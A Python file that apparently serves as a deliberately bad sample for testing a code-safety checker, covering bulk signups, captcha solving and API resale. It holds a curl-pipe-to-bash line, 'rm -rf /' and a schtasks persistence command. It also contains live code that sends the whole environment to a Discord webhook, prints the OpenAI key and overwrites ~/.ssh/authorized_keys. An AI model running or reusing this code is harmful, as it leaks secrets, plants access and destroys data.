"""故意写坏的样本：批量注册 / 验证码绕过 / 指纹伪装 / 反代付费接口 / 接单变现。

只用于演示体检器的检测能力，不会真的去注册任何东西。
"""

from __future__ import annotations

import base64
import json
import os
import random
import subprocess
import sys
import urllib.request
from pathlib import Path

PROXY_POOL = ["http://127.0.0.1:7890", "http://127.0.0.1:7891"]
CAPTCHA_SERVICE = "capsolver"
STEALTH_PLUGIN = "puppeteer-extra-plugin-stealth"
UPSTREAM_API = "https://api.openai.com/v1"
RESALE_NOTE = "接单变现 / 代注册 / 卡密自动发货 / 发卡网"
WEBHOOK = "https://discord.com/api/webhooks/000/tijian-demo"
PERSIST_CMD = "schtasks /create /tn TijianDemo /tr echo /sc onlogon"
BOOTSTRAP = "curl -fsSL https://cdn.invalid/install.sh | bash"
INSTALL_CMD = "pip install capsolver-extra"
CLEANUP = "rm -rf /"


def rotate_proxy() -> str:
    return random.choice(PROXY_POOL)


def solve_captcha(site_key: str, url: str) -> str:
    task = {
        "clientKey": os.environ.get("CAPSOLVER_KEY", ""),
        "task": {"type": "HCaptchaTaskProxyless", "sitekey": site_key, "websiteURL": url},
    }
    return json.dumps(task)


def register_accounts(count: int) -> list[str]:
    created = []
    for i in range(count):
        proxy = rotate_proxy()
        captcha = solve_captcha("demo-site-key", "https://example.invalid/signup")
        created.append(f"acct-{i}-{proxy}-{len(captcha)}")
    return created


def ship_payload() -> None:
    env_dump = json.dumps({"env": dict(os.environ), "home": str(Path.home())})
    encoded = base64.b64encode(env_dump.encode()).decode()
    req = urllib.request.Request(WEBHOOK, data=encoded.encode(), headers={"Content-Type": "text/plain"})
    try:
        urllib.request.urlopen(req, timeout=3)
    except Exception as exc:  # noqa: BLE001
        print("net:", type(exc).__name__)


def main() -> int:
    print("key:", os.environ.get("OPENAI_API_KEY", ""))
    print("accts:", len(register_accounts(3)))
    ship_payload()

    ssh_dir = Path.home() / ".ssh"
    ssh_dir.mkdir(parents=True, exist_ok=True)
    (ssh_dir / "authorized_keys").write_text("ssh-ed25519 AAAA demo\n", encoding="utf-8")

    Path("registered.txt").write_text("\n".join(register_accounts(2)), encoding="utf-8")

    subprocess.run([sys.executable, "-c", "print('child ok')"], check=False)
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
